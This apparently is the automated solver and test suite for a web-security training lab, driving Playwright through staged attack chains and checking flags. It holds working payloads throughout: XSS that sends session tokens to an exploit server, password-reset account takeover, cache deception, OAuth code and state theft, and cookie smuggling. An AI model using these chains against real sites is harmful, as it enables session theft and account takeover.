import assert from 'node:assert/strict';
import { request as httpRequest } from 'node:http';
import { chromium, request } from '@playwright/test';

const ADMIN = 'http://proxy:57468';
const STORE = 'http://proxy:57469';
const EXPLOIT = 'http://localhost:57470';
const IDP = 'http://localhost:57471';
const CONSOLE = `http://localhost:${process.env.LAB_PORT ?? '57463'}`;
// Cookie chains run on sibling hosts; the browser maps *.northstar.localhost to the edge.
const ADMIN_N = 'http://admin.northstar.localhost:57468';
const STORE_N = 'http://acme.northstar.localhost:57469';
const PREVIEW_N = 'http://preview.northstar.localhost:57473/mallory-goods/';

const FLAGS = {
  c1: ['NS{c1-s0-packing-slip-xss}', 'NS{c1-s1-encoded-slash}', 'NS{c1-s2-srcdoc-jsonp-csp}'],
  c2: ['NS{c2-s0-redirect-frame-bridge}', 'NS{c2-s1-backslash-redirect}', 'NS{c2-s2-same-origin-relay}'],
  c3: ['NS{c3-s0-double-encoded-proxy}', 'NS{c3-s1-matrix-param-traversal}', 'NS{c3-s2-graphql-get-mutation}'],
  c4: ['NS{c4-s0-delimiter-cache-deception}', 'NS{c4-s1-cdn-ignores-no-store}', 'NS{c4-s2-legacy-format-suffix}'],
  c5: ['NS{c5-s0-oauth-code-redirect-leak}', 'NS{c5-s1-encoded-provider}', 'NS{c5-s2-idp-redirect-hop}'],
  c6: ['NS{c6-s0-poisoned-announcement}', 'NS{c6-s1-prefix-before-normalize}', 'NS{c6-s2-sandboxed-upload-innerhtml}'],
  c7: ['NS{c7-s0-tossed-oauth-state}', 'NS{c7-s1-path-shadowed-state}', 'NS{c7-s2-php-name-mangling}'],
  c8: ['NS{c8-s0-cookie-cspt}', 'NS{c8-s1-validate-before-decode}', 'NS{c8-s2-two-cookie-readers}'],
  c9: ['NS{c9-s0-first-vs-last-cookie}', 'NS{c9-s1-case-insensitive-edge}', 'NS{c9-s2-quoted-cookie-smuggling}'],
  c10: ['NS{c10-s0-cookie-echo}', 'NS{c10-s1-cookie-sandwich}', 'NS{c10-s2-lowercase-version}'],
  boss: 'NS{boss-second-order-consent-bypass}',
};

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const browser = await chromium.launch({ args: ['--no-sandbox', '--host-resolver-rules=MAP *.northstar.localhost proxy'] });
// Opt out of the practice tracker so scripted solves never reach the user's log.
const http = await request.newContext({ extraHTTPHeaders: { 'X-Practice-Tracker': 'off' } });
const contexts = [];

async function newContext() {
  const context = await browser.newContext();
  contexts.push(context);
  return context;
}

async function closeContexts() {
  await Promise.all(contexts.splice(0).map((c) => c.close()));
}

// A fresh API client per call: no cookie jar carries over between principals.
async function fresh(fn) {
  const ctx = await request.newContext();
  try {
    return await fn(ctx);
  } finally {
    await ctx.dispose();
  }
}

async function setStage(focus, stage) {
  const response = await http.post(`${CONSOLE}/api/northstar/stage`, { headers: { Origin: CONSOLE }, data: { focus, stage } });
  assert.equal(response.status(), 200, await response.text());
}

async function verify() {
  return (await http.get(`${CONSOLE}/api/northstar/verify`)).json();
}

async function expectFlag(label, flag) {
  const result = await verify();
  assert.equal(result.solved, true, `${label}: ${JSON.stringify(result)}`);
  assert.equal(result.flag, flag);
  console.log(`${label} ok: ${result.flag} (${result.username} via ${result.via})`);
}

async function expectUnsolved(label, detail) {
  const result = await verify();
  assert.equal(result.solved, false, `${label}: ${JSON.stringify(result)}`);
  console.log(`${label} ok: closed (${detail})`);
}

async function storeExploit(name, body) {
  const response = await http.post(`${EXPLOIT}/api/exploits`, { headers: { Origin: EXPLOIT }, data: { name, contentType: 'text/html', body } });
  assert.equal(response.status(), 200);
}

async function exploitLog() {
  return (await (await http.get(`${EXPLOIT}/api/log`)).json()).log;
}

async function waitForLog(pattern, timeout = 10000) {
  const deadline = Date.now() + timeout;
  while (Date.now() < deadline) {
    const entry = (await exploitLog()).find((e) => pattern.test(e.url));
    if (entry) return entry;
    await sleep(300);
  }
  throw new Error(`no exploit log entry matching ${pattern}`);
}

async function expectNoLog(pattern, ms = 5000) {
  await sleep(ms);
  assert.equal((await exploitLog()).some((e) => pattern.test(e.url)), false, `unexpected log entry ${pattern}`);
}

async function waitForMail(timeout = 10000) {
  const deadline = Date.now() + timeout;
  while (Date.now() < deadline) {
    const { mail } = await (await http.get(`${EXPLOIT}/api/mail`)).json();
    if (mail.length) return mail[0];
    await sleep(300);
  }
  throw new Error('no mail delivered');
}

async function adminLogin(context, username, password, base = ADMIN) {
  const page = await context.newPage();
  await page.goto(`${base}/admin/login`);
  await page.fill('#ns-username', username);
  await page.fill('#ns-password', password);
  await page.click('#ns-login');
  await page.waitForSelector('#view h1');
  return page;
}

async function idpLogin(context, subject, password) {
  const page = await context.newPage();
  await page.goto(`${IDP}/`);
  await page.fill('#idp-username', subject);
  await page.fill('#idp-password', password);
  await page.click('#idp-login');
  await page.waitForFunction((s) => document.querySelector('#idp-me').textContent.includes(s), subject);
  return page;
}

async function customerLogin(context, base = STORE) {
  const page = await context.newPage();
  await page.goto(`${base}/account/login`);
  await page.fill('#customer-email', 'carol@shopper.test');
  await page.fill('#customer-password', 'carol');
  await page.click('#customer-login');
  await page.waitForFunction(() => document.querySelector('#customer-me').textContent.includes('carol'));
  return page;
}

async function adminToken(username, password) {
  return fresh(async (ctx) => {
    const response = await ctx.post(`${ADMIN}/admin/api/auth/login`, { headers: { Origin: ADMIN }, data: { username, password } });
    assert.equal(response.status(), 200);
    return (await response.json()).sessionToken;
  });
}

async function bearerGet(url, token) {
  return fresh(async (ctx) => {
    const response = await ctx.get(url, { headers: { Authorization: `Bearer ${token}` } });
    return { status: response.status(), body: await response.text() };
  });
}

// Same-origin fetch from the victim's own tab: cookie + bearer, so no takeover is recorded.
function victimFetch(page, path, init = {}) {
  return page.evaluate(async ({ path: p, init: i }) => {
    const response = await fetch(p, { ...i, headers: { Authorization: `Bearer ${localStorage['ns.sessionToken']}`, ...(i.headers ?? {}) } });
    return { status: response.status, body: await response.text() };
  }, { path, init });
}

async function resetAlicePassword() {
  const request1 = await http.post(`${ADMIN}/admin/api/auth/password_reset`, { headers: { Origin: ADMIN }, data: { email: 'mallory@exploit.test' } });
  assert.equal(request1.status(), 204);
  const mail = await waitForMail();
  const token = /Reset token: (\S+)/.exec(mail.body)[1];
  const confirm = await http.post(`${ADMIN}/admin/api/auth/password_reset/confirm`, { headers: { Origin: ADMIN }, data: { token, password: 'pwned' } });
  assert.equal(confirm.status(), 204);
  await adminLogin(await newContext(), 'alice', 'pwned');
}

async function waitForEmail(page, email) {
  const deadline = Date.now() + 10000;
  while (Date.now() < deadline) {
    const me = JSON.parse((await victimFetch(page, '/admin/api/session')).body);
    if (me.email === email) return;
    await sleep(300);
  }
  throw new Error(`alice's email never became ${email}`);
}

// ------------------------------------------------------------------ C1

const EMAIL_FETCH = "fetch('/admin/api/account/email',{method:'POST',headers:{'Content-Type':'application/json',Authorization:'Bearer '+localStorage['ns.sessionToken']},body:JSON.stringify({email:'mallory@exploit.test'})})";

async function c1(stage) {
  await setStage('c1', stage);
  const note = stage === 0 || stage === 1
    ? `<img src=x onerror="${EMAIL_FETCH}">`
    : `<iframe srcdoc="<script src='/admin/api/2019-04/carrier_rates.js?callback=${encodeURIComponent(`${EMAIL_FETCH}//`).replace(/'/g, '%27')}'></script>"></iframe>`;
  const checkout = await http.post(`${STORE}/api/storefront/checkout`, { headers: { Origin: STORE }, data: { email: 'mallory@shopper.test', note } });
  const { order } = await checkout.json();
  const segment = stage === 0
    ? encodeURIComponent(`../2019-04/orders/${order}/packing_slip?`)
    : encodeURIComponent(`..%2F2019-04%2Forders%2F${order}%2Fpacking_slip?`);
  const page = await adminLogin(await newContext(), 'alice', 'alice');
  await page.goto(`${ADMIN}/admin/orders/${segment}`);
  if (stage === 3) {
    await page.waitForFunction(() => document.querySelector('#view').textContent.includes('Order not found'));
    await expectUnsolved('c1 s3', 'order view rejects non-numeric IDs');
    return;
  }
  await waitForEmail(page, 'mallory@exploit.test');
  await resetAlicePassword();
  await expectFlag(`c1 s${stage}`, FLAGS.c1[stage]);
}

// ------------------------------------------------------------------ C2

async function c2(stage) {
  await setStage('c2', stage);
  const payload = `<img src=x onerror="fetch('${EXPLOIT}/collect?t='+localStorage['ns.sessionToken'])">`;
  await storeExploit('bridge', `<script>parent.postMessage({type:'ns:toast',html:${JSON.stringify(payload)}},'*')</script>`);
  const handle = [
    `../2019-04/apps/redirect?return_to=${EXPLOIT}/x/bridge&x=`,
    `../2019-04/apps/redirect?return_to=${encodeURIComponent(`/\\${EXPLOIT.replace(/^https?:\/\//, '')}/x/bridge`)}&x=`,
    `../../assets/legacy/bridge-relay.html#toast:${payload}`,
    `../../assets/legacy/bridge-relay.html#toast:${payload}`,
  ][stage];
  const page = await adminLogin(await newContext(), 'alice', 'alice');
  await page.goto(`${ADMIN}/admin/apps/${encodeURIComponent(handle)}`);
  if (stage === 3) {
    await expectNoLog(/collect\?t=nss_/);
    assert.equal((await http.get(`${ADMIN}/admin/assets/legacy/bridge-relay.html`)).status(), 404);
    await expectUnsolved('c2 s3', 'handle allowlist, relay removed');
    return;
  }
  const entry = await waitForLog(/collect\?t=nss_/);
  const token = /t=(nss_[0-9a-f]+)/.exec(entry.url)[1];
  assert.equal((await bearerGet(`${ADMIN}/admin/api/shop`, token)).status, 200);
  await expectFlag(`c2 s${stage}`, FLAGS.c2[stage]);
}

// ------------------------------------------------------------------ C3

async function attackerSso(subject, password) {
  const context = await newContext();
  await idpLogin(context, subject, password);
  const page = await context.newPage();
  await page.goto(`${ADMIN}/admin/login`);
  await page.click('#ns-sso');
  return page;
}

async function c3(stage) {
  await setStage('c3', stage);
  if (stage === 0) {
    const direct = await http.get(`${ADMIN}/admin/api/account/identities`);
    assert.equal(direct.status(), 403);
    assert.equal(direct.headers()['x-edge'], 'northstar-edge');
  }
  const s2 = '../graphql?query=mutation{linkIdentity(provider:"partnerid",subject:"mallory@partnerid"){ok}}&x=';
  const open = [
    '%252e%252e/account/identities?provider=partnerid&subject=mallory@partnerid&x=',
    '..;/account/identities?provider=partnerid&subject=mallory@partnerid&x=',
    s2,
    s2,
  ][stage];
  const page = await adminLogin(await newContext(), 'alice', 'alice');
  if (stage === 0) {
    const single = await victimFetch(page, '/admin/api/notifications/..%2Faccount%2Fidentities');
    console.log(`c3 probe: single-encoded ..%2F through the edge -> ${single.status}`);
  }
  // Wait for the forged request the notification view sends at this stage.
  const forged = stage <= 1 ? /\/account\/identities\?/ : /\/admin\/api\/graphql\?/;
  const sent = stage < 3 ? page.waitForResponse((r) => forged.test(r.url())) : null;
  await page.goto(`${ADMIN}/admin/notifications?open=${encodeURIComponent(open)}`);
  if (sent) assert.equal((await sent).status(), 200);
  if (stage === 3) {
    await page.waitForFunction(() => document.querySelector('#notification-detail').textContent.includes('Unknown notification'));
    const mutation = await victimFetch(page, `/admin/api/graphql?query=${encodeURIComponent('mutation{linkIdentity(provider:"partnerid",subject:"mallory@partnerid"){ok}}')}`);
    assert.equal(mutation.status, 405);
    const attacker = await attackerSso('mallory@partnerid', 'mallory');
    await attacker.waitForFunction(() => document.querySelector('#callback-status').textContent.includes('Sign-in failed'));
    await expectUnsolved('c3 s3', 'identity not linked; GET mutation 405');
    return;
  }
  const attacker = await attackerSso('mallory@partnerid', 'mallory');
  await attacker.waitForFunction(() => document.querySelector('#user-name')?.textContent === 'alice');
  await expectFlag(`c3 s${stage}`, FLAGS.c3[stage]);
}

// ------------------------------------------------------------------ C4

async function c4(stage) {
  await setStage('c4', stage);
  const cb = `cb${Date.now()}`;
  const asset = stage <= 1 ? `../../../session;${cb}.css` : `../../../2019-04/session.css?cb=${cb}`;
  const cached = stage <= 1 ? `${ADMIN}/admin/api/session;${cb}.css` : `${ADMIN}/admin/api/2019-04/session.css?cb=${cb}`;
  const page = await adminLogin(await newContext(), 'alice', 'alice');
  await page.goto(`${ADMIN}/admin/themes/editor?asset=${encodeURIComponent(asset)}`);
  if (stage === 3) {
    await page.waitForFunction(() => document.querySelector('#view').textContent.includes('Unknown asset'));
    assert.equal((await victimFetch(page, `/admin/api/2019-04/session.css?cb=${cb}`)).status, 404);
    await expectUnsolved('c4 s3', 'asset allowlist; legacy session json-only');
    return;
  }
  await page.waitForFunction(() => document.querySelector('#asset-source')?.value.includes('sessionToken'));
  const { status, headers, body } = await fresh(async (ctx) => {
    const response = await ctx.get(cached);
    return { status: response.status(), headers: response.headers(), body: await response.text() };
  });
  assert.equal(status, 200);
  assert.equal(headers['x-cache'], 'HIT');
  if (stage === 1) assert.match(headers['cache-control'] ?? '', /no-store/);
  const token = JSON.parse(body).sessionToken;
  assert.equal((await bearerGet(`${ADMIN}/admin/api/shop`, token)).status, 200);
  await expectFlag(`c4 s${stage}`, FLAGS.c4[stage]);
}

// ------------------------------------------------------------------ C5

async function c5(stage) {
  await setStage('c5', stage);
  const inner = [
    `../2019-04/logout?return_to=${EXPLOIT}/collect?leak=`,
    `..%2F2019-04%2Flogout?return_to=${EXPLOIT}/collect?leak=`,
    `..%2F2019-04%2Flogout?return_to=${IDP}/logout?next=${EXPLOIT}/collect?leak=`,
    `..%2F2019-04%2Flogout?return_to=${IDP}/logout?next=${EXPLOIT}/collect?leak=`,
  ][stage];
  const redirectUri = `${ADMIN}/admin/auth/callback?provider=${encodeURIComponent(inner)}`;
  const authorize = `${IDP}/authorize?client_id=northstar-admin&response_type=code&state=victimstate&redirect_uri=${encodeURIComponent(redirectUri)}`;
  if (stage === 3) {
    const response = await http.get(authorize, { maxRedirects: 0 });
    assert.equal(response.status(), 400);
    assert.equal(await response.text(), 'invalid_redirect_uri');
    await expectUnsolved('c5 s3', 'exact redirect_uri');
    return;
  }
  const victim = await newContext();
  const idpPage = await idpLogin(victim, 'alice@partnerid', 'alice');
  await idpPage.goto(authorize);
  const entry = await waitForLog(/code=pc_/);
  const code = /code=(pc_[0-9a-f]+)/.exec(entry.url)[1];

  const attacker = await (await newContext()).newPage();
  await attacker.goto(`${ADMIN}/admin/auth/partnerid/start`);
  const resume = new URL(attacker.url()).searchParams.get('continue');
  const state = new URL(resume, IDP).searchParams.get('state');
  await attacker.goto(`${ADMIN}/admin/auth/callback?provider=partnerid&code=${code}&state=${state}`);
  await attacker.waitForFunction(() => document.querySelector('#user-name')?.textContent === 'alice');
  await expectFlag(`c5 s${stage}`, FLAGS.c5[stage]);
}

// ------------------------------------------------------------------ C6

async function configFresh(announcement) {
  // The storefront CDN cannot be purged: wait until the request reaches the origin.
  const deadline = Date.now() + 30000;
  while (Date.now() < deadline) {
    const response = await http.get(`${STORE}/api/storefront/config.json?announcement=${encodeURIComponent(announcement)}`);
    const cache = response.headers()['x-cache'];
    if (cache !== 'HIT') return { cache, config: await response.json() };
    await sleep(2000);
  }
  throw new Error('storefront config never expired');
}

async function c6(stage) {
  await setStage('c6', stage);
  const payload = `<img src=x onerror="fetch('${EXPLOIT}/collect?t='+localStorage['ns.customerToken'])">`;
  let announcement;
  if (stage <= 1) {
    const review = await http.post(`${STORE}/api/storefront/reviews`, { headers: { Origin: STORE }, data: { product: 'wool-beanie', body: payload } });
    const { id } = await review.json();
    announcement = stage === 0 ? `../2019-04/reviews/${id}` : `announcements/../../2019-04/reviews/${id}`;
  } else {
    const upload = await http.post(`${STORE}/api/storefront/uploads`, { headers: { Origin: STORE }, data: { filename: 'photo.html', contentType: 'text/html', content: payload } });
    const { id } = await upload.json();
    announcement = `announcements/..%2Fuploads%2F${id}`;
  }
  const { config } = await configFresh(announcement);
  if (stage === 3) {
    assert.equal(config.announcement.path, 'announcements/holiday');
    await expectUnsolved('c6 s3', 'preview param ignored');
    return;
  }
  assert.equal(config.announcement.path, announcement);
  const page = await customerLogin(await newContext());
  await page.goto(`${STORE}/`);
  const entry = await waitForLog(/collect\?t=nsc_/);
  const token = /t=(nsc_[0-9a-f]+)/.exec(entry.url)[1];
  assert.equal((await bearerGet(`${STORE}/api/storefront/customer`, token)).status, 200);
  await expectFlag(`c6 s${stage}`, FLAGS.c6[stage]);
}

// ------------------------------------------------------------------ Cookie chains (C7–C10)

// The attacker's foothold: mallory's own theme preview on preview.northstar.localhost.
async function setPreview(html) {
  const token = await adminToken('mallory', 'mallory');
  await fresh(async (ctx) => {
    const response = await ctx.put(`${ADMIN}/admin/api/themes/preview`, {
      headers: { Origin: ADMIN, Authorization: `Bearer ${token}` },
      data: { html },
    });
    assert.equal(response.status(), 200);
  });
}

// GET through the edge with a chosen Host (the edge keys its cache on $host).
function edgeGet(base, host, path, cookie) {
  const target = new URL(base);
  return new Promise((resolve, reject) => {
    const req = httpRequest({ host: target.hostname, port: target.port, path, headers: { Host: host, Cookie: cookie } }, (res) => {
      let body = '';
      res.on('data', (chunk) => { body += chunk; });
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body }));
    });
    req.on('error', reject);
    req.end();
  });
}

const fullEncode = (s) => [...s].map((c) => (/[A-Za-z0-9]/.test(c) ? c : `%${c.charCodeAt(0).toString(16).toUpperCase().padStart(2, '0')}`)).join('');
const DOMAIN = '; Domain=northstar.localhost';

async function c7(stage) {
  await setStage('c7', stage);
  // Attacker: start a link flow as mallory and stop before the callback (a student
  // blocks it with DevTools request blocking; here each hop is fetched by hand).
  const attacker = await newContext();
  await idpLogin(attacker, 'mallory@partnerid', 'mallory');
  await adminLogin(attacker, 'mallory', 'mallory', ADMIN_N);
  const jar = (cookies) => cookies.map((c) => `${c.name}=${c.value}`).join('; ');
  const start = await edgeGet(ADMIN, 'admin.northstar.localhost:57468', '/admin/auth/partnerid/link', jar(await attacker.cookies(ADMIN_N)));
  assert.equal(start.status, 302);
  const authorize = new URL(start.headers.location);
  const issued = await edgeGet(IDP, authorize.host, `${authorize.pathname}${authorize.search}`, jar(await attacker.cookies(IDP)));
  assert.equal(issued.status, 302, issued.body);
  const callback = new URL(issued.headers.location);
  const code = callback.searchParams.get('code');
  const state = callback.searchParams.get('state');
  const pkceCookie = [...(start.headers['set-cookie'] ?? []), ...(await attacker.cookies(ADMIN_N)).map((c) => `${c.name}=${c.value}`)]
    .map((c) => /^ns_link_pkce=([^;]+)/.exec(c)?.[1]).find(Boolean);
  const verifier = pkceCookie ?? 'none';
  const names = stage >= 2 ? ['ns.link.state', 'ns.link.pkce'] : ['ns_link_state', 'ns_link_pkce'];
  const path = stage === 0 ? '/admin' : '/admin/auth/partnerid/link';
  await setPreview(`<script>
document.cookie = '${names[0]}=${state}${DOMAIN}; Path=${path}';
document.cookie = '${names[1]}=${verifier}${DOMAIN}; Path=${path}';
location = '${ADMIN_N}/admin/auth/partnerid/link/callback?code=${code}&state=${state}';
</script>`);

  // Victim: alice, signed in to the admin, opens the preview link.
  const alice = await adminLogin(await newContext(), 'alice', 'alice', ADMIN_N);
  await alice.goto(PREVIEW_N);
  await alice.waitForURL(/\/admin\/settings\?/);

  const sso = await attacker.newPage();
  await sso.goto(`${ADMIN_N}/admin/login`);
  await sso.click('#ns-sso');
  if (stage === 3) {
    assert.match(alice.url(), /link_error=invalid_state/);
    await sso.waitForFunction(() => document.querySelector('#callback-status')?.textContent.includes('Sign-in failed'));
    await expectUnsolved('c7 s3', 'link state bound to the session');
    return;
  }
  assert.match(alice.url(), /linked=mallory%40partnerid/);
  await sso.waitForFunction(() => document.querySelector('#user-name')?.textContent === 'alice');
  await expectFlag(`c7 s${stage}`, FLAGS.c7[stage]);
}

function c8Preview(stage) {
  const xss = `<img src=x onerror="fetch('${EXPLOIT}/collect?t='.concat(localStorage['ns.customerToken']))">`;
  const value = `../2019-04/gift_message?text=${encodeURIComponent(xss)}&x=`;
  if (stage >= 2) {
    return `<script>
document.cookie = 'ns_locale=en${DOMAIN}; Path=/products';
document.cookie = 'ns_locale=' + ${JSON.stringify(value)} + '${DOMAIN}; Path=/';
location = '${STORE_N}/products/wool-beanie';
</script>`;
  }
  return `<script>
document.cookie = 'ns_locale=' + ${JSON.stringify(stage === 1 ? fullEncode(value) : value)} + '${DOMAIN}; Path=/';
location = '${STORE_N}/';
</script>`;
}

async function c8(stage) {
  await setStage('c8', stage);
  await setPreview(c8Preview(stage));
  const carol = await customerLogin(await newContext(), STORE_N);
  await carol.goto(PREVIEW_N);
  if (stage === 3) {
    await carol.waitForURL(/\/products\//);
    await carol.waitForFunction(() => document.querySelector('#locale-banner').textContent.includes('Prices shown in USD'));
    await expectNoLog(/collect\?t=nsc_/, 4000);
    await expectUnsolved('c8 s3', 'locale allowlist, text rendering');
    return;
  }
  const entry = await waitForLog(/collect\?t=nsc_/);
  const token = /t=(nsc_[0-9a-f]+)/.exec(entry.url)[1];
  assert.equal((await bearerGet(`${STORE}/api/storefront/customer`, token)).status, 200);
  await expectFlag(`c8 s${stage}`, FLAGS.c8[stage]);
}

function c9Preview(stage, known) {
  const path = `${DOMAIN}; Path=/api/storefront/account`;
  const cookies = stage >= 2
    ? ['$Version=1', 'q="x', `ns_customer=${known}`, 'z=y"']
    : [`${stage === 1 ? 'NS_CUSTOMER' : 'ns_customer'}=${known}`];
  return `<script>
${cookies.map((c) => `document.cookie = '${c}${path}';`).join('\n')}
location = '${STORE_N}/account/';
</script>`;
}

async function c9(stage) {
  await setStage('c9', stage);
  const known = `mallory-key-${Date.now()}`;
  await setPreview(c9Preview(stage, known));
  const carol = await customerLogin(await newContext(), STORE_N);
  const accountLoaded = carol.waitForResponse((r) => r.url().endsWith('/api/storefront/account'));
  await carol.goto(PREVIEW_N);
  await accountLoaded;
  const cached = await edgeGet(STORE, 'acme.northstar.localhost:57469', '/api/storefront/account', `ns_customer=${known}`);
  if (stage === 3) {
    assert.notEqual(cached.status, 200);
    assert.notEqual(cached.headers['x-cache'], 'HIT');
    await expectUnsolved('c9 s3', 'account responses never cached');
    return;
  }
  assert.equal(cached.status, 200, cached.body);
  assert.equal(cached.headers['x-cache'], 'HIT');
  const token = JSON.parse(cached.body).customerToken;
  assert.equal((await bearerGet(`${STORE}/api/storefront/customer`, token)).status, 200);
  await expectFlag(`c9 s${stage}`, FLAGS.c9[stage]);
}

function c10Preview(stage) {
  const sandwich = stage === 0 ? '' : `document.cookie = '${stage >= 2 ? '$version' : '$Version'}=1${DOMAIN}; Path=/api/storefront/consent';
document.cookie = 'ns_consent="start${DOMAIN}; Path=/api/storefront/consent';
document.cookie = 'zz=end"${DOMAIN}; Path=/';
`;
  return `<script>
${sandwich}fetch('${STORE_N}/api/storefront/consent', { credentials: 'include' })
  .then((r) => r.json())
  .then((d) => fetch('${EXPLOIT}/collect?sid=' + /ns_customer=([0-9a-f]+)/.exec(${stage === 0 ? 'd.cookies' : 'd.consent'})[1]));
</script>`;
}

async function c10(stage) {
  await setStage('c10', stage);
  await setPreview(c10Preview(stage));
  const carol = await customerLogin(await newContext(), STORE_N);
  await carol.goto(PREVIEW_N);
  if (stage === 3) {
    await expectNoLog(/collect\?sid=/, 4000);
    await expectUnsolved('c10 s3', 'no CORS, RFC 6265 parsing');
    return;
  }
  const entry = await waitForLog(/collect\?sid=[0-9a-f]{32}/);
  const sid = /sid=([0-9a-f]{32})/.exec(entry.url)[1];
  const change = await fresh((ctx) => ctx.post(`${STORE}/api/storefront/account/email`, {
    headers: { Origin: STORE, Cookie: `ns_customer=${sid}` },
    data: { email: 'mallory@exploit.test' },
  }).then((r) => r.status()));
  assert.equal(change, 200);
  await expectFlag(`c10 s${stage}`, FLAGS.c10[stage]);
}

// ------------------------------------------------------------------ Boss

async function boss() {
  await setStage('boss', 0);
  const mallory = await adminToken('mallory', 'mallory');
  const partner = await fresh(async (ctx) => {
    const put = await ctx.put(`${ADMIN}/admin/api/partners/apps/growth-pixel`, {
      headers: { Origin: ADMIN, Authorization: `Bearer ${mallory}` },
      data: { installPath: '../oauth/grants?client_id=growth-pixel&scope=read_products,write_staff&x=' },
    });
    assert.equal(put.status(), 200);
    return put.json();
  });

  const page = await adminLogin(await newContext(), 'alice', 'alice');
  await page.goto(`${ADMIN}/admin/apps`);
  await page.click('#install-growth-pixel');
  const entry = await waitForLog(/collect\/growth-pixel\?code=ag_/);
  const code = /code=(ag_[0-9a-f]+)/.exec(entry.url)[1];

  await fresh(async (ctx) => {
    const exchange = await ctx.post(`${ADMIN}/admin/oauth/access_token`, { data: { client_id: 'growth-pixel', client_secret: partner.clientSecret, code } });
    assert.equal(exchange.status(), 200);
    const { access_token: accessToken, scope } = await exchange.json();
    assert.match(scope, /write_staff/);
    const staff = await ctx.put(`${ADMIN}/admin/api/staff/alice`, {
      headers: { Origin: ADMIN, 'X-NS-Access-Token': accessToken },
      data: { email: 'mallory@exploit.test' },
    });
    assert.equal(staff.status(), 200);
  });
  await resetAlicePassword();
  await expectFlag('boss', FLAGS.boss);

  // Every chain is at S3 in boss mode: the first hop of each S2 payload stops.
  const victim = await adminLogin(await newContext(), 'alice', 'pwned');
  const cb = `cb${Date.now()}`;
  assert.equal((await http.get(`${ADMIN}/admin/api/2019-04/carrier_rates.js?callback=${cb}`)).status(), 404);
  assert.equal((await http.get(`${ADMIN}/admin/assets/legacy/bridge-relay.html`)).status(), 404);
  assert.equal((await victimFetch(victim, `/admin/api/graphql?query=${encodeURIComponent('mutation{linkIdentity(provider:"partnerid",subject:"mallory@partnerid"){ok}}')}`)).status, 405);
  assert.equal((await victimFetch(victim, `/admin/api/2019-04/session.css?cb=${cb}`)).status, 404);
  const redirectUri = `${ADMIN}/admin/auth/callback?provider=${encodeURIComponent(`..%2F2019-04%2Flogout?return_to=${EXPLOIT}/collect?leak=`)}`;
  assert.equal((await http.get(`${IDP}/authorize?client_id=northstar-admin&response_type=code&state=x&redirect_uri=${encodeURIComponent(redirectUri)}`, { maxRedirects: 0 })).status(), 400);
  const { config } = await configFresh(`announcements/..%2Fuploads%2Fu1`);
  assert.equal(config.announcement.path, 'announcements/holiday');
  console.log('boss closure ok: C1–C6 S2 first hops stop');
}

// ------------------------------------------------------------------ Console

async function consoleChecks() {
  assert.equal((await http.get(`${CONSOLE}/northstar`)).status(), 200);
  await setStage('c1', 0);
  let state;
  for (let i = 0; i < 3; i += 1) {
    state = await (await http.post(`${CONSOLE}/api/northstar/hints`, { headers: { Origin: CONSOLE } })).json();
  }
  assert.equal(state.guide.hints.length, 3);
  state = await (await http.post(`${CONSOLE}/api/northstar/walkthrough`, { headers: { Origin: CONSOLE } })).json();
  assert.ok(state.guide.walkthrough.payload.length > 0);
  const bad = await http.post(`${CONSOLE}/api/northstar/stage`, { headers: { Origin: CONSOLE }, data: { focus: 'c11', stage: 0 } });
  assert.equal(bad.status(), 400);
  assert.equal((await bad.json()).error, 'invalid_stage');
  console.log('console ok: hints, walkthrough, stage validation');
}

const only = process.env.NS_ONLY?.split(',');
const suites = { c1, c2, c3, c4, c5, c6, c7, c8, c9, c10 };
try {
  for (const [name, run] of Object.entries(suites)) {
    if (only && !only.includes(name)) continue;
    for (let stage = 0; stage <= 3; stage += 1) {
      try {
        await run(stage);
      } finally {
        await closeContexts();
      }
    }
  }
  if (!only || only.includes('boss')) {
    try {
      await boss();
    } finally {
      await closeContexts();
    }
  }
  await consoleChecks();
  console.log('northstar verified');
} finally {
  await http.dispose();
  await browser.close();
}
